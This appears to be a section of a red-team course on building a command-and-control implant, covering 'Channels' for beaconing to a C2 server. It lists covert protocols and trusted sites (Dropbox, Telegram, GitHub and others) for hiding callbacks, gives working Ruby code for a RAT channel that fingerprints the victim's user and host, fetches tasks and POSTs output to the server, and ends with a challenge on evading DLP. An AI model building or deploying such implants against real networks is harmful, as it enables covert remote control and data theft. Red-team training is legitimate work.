## Channels
The Channel is designed to get data in and out of our target network. Specifically, it should implement a way of getting instructions from the C2 server, and sending back any output data from those instructions. A classic example of this is to use HTTP(S) GET to recieve instructions, and HTTP(S) POST to send back output. Channels are the counterparts to the Stations they call back to.

While most C2 frameworks utilize HTTP(S) GET and POST to transfer data, there are many other ways to get data in and out of a network. You could leverage other common protocols if they are allowed outbound, including:

| | | |
|---|---|---|
| Websockets | FTP | DNS |
| DNS over HTTPS | ICMP | SMTP/POP/IMAP |
| STUN/TURN | Raw TCP/UDP | QUIC |

Rather than buying a domain to use as a C2 callback and hoping the target's web proxy allows access to our domain, we can also leverage commonly trusted websites to facilitate passing data to and from our RATs:

| | | |
|---|---|---|
| Dropbox | Google Drive | O365 |
| Telegram | Twitter | LinkedIn |
| Github | BitBucket | Google Scripts |

This technique is known as C3, or Living Off Trusted Sites ([LOTS](https://lots-project.com/)). You could also mix protocols, like obtaining instructions over HTTP, and sending ouput via SMTP. All we need to achieve is consitent data in and data out.

Example HTTP Channel:
```ruby
class Channel
  require 'socket'
  require 'uri'
  require 'net/http' 
  
  def initialize()
    @server = envkey()
    @crypto = Crypto.new
    imp_id = 'demo1'
    user = ENV["USER"]
    host = Socket.gethostname
    dom = Socket.gethostname #Stub with hostname for Demo
    rand = (0...5).map{(97+ rand(26)).chr}.join
    @rat_id = Base64.encode64("#{rand}:#{imp_id}:#{dom}:#{host}:#{user}")
  end
  
  def get_task()
    get_task = URI("#{@server}/?id=#{@rat_id}")
    enc_task = Net::HTTP.get_response(get_task)
    @crypto.dec(enc_task.body)
  end
  
  def task_io(data)
    enc_output = @crypto.enc(data)
    post_output = URI("#{@server}/")
    post_response = Net::HTTP.post(post_output, enc_output)
    post_response.body
  end
end
```

Note that we include instance variables for our Station, Crypto, and RAT ID inside the Channel class. The Channel is the only functional unit of our Implant that requires this information to perform its functions.

The RAT's ID is made up of several important values:
- rand - A random value to uniquely identify each RAT instance.capabilities of the RAT.
- imp_id - A unique identifier for this Implant. The server can use this value to determine the 
- host - The host name of the target computer.
- dom - The internal Domain the computer is attached to.
- user - The current username associated with the RAT process.

Technically, we could just use 'rand' as the RAT ID and still orchestrate individual RATs. However, from an operational standpoint, we need adequate logs for every RAT that calls home. If a RAT calls home at an odd hour, and dies before the operator is able to interact with it, then we at least need the minimal information required to understand who ran the Implant on which system. This information can be critical for proper artifact disclosure. Therefore, each of these key pieces of information is valuable enough to warrant a few additional lines of code.

Challenge: The example Channel above has a flaw that could allow a DLP solution to identify sensitive information (usernames) leaving the network. How can we tweak the code to make our communications more secure? What else do we need to modify to make this change?
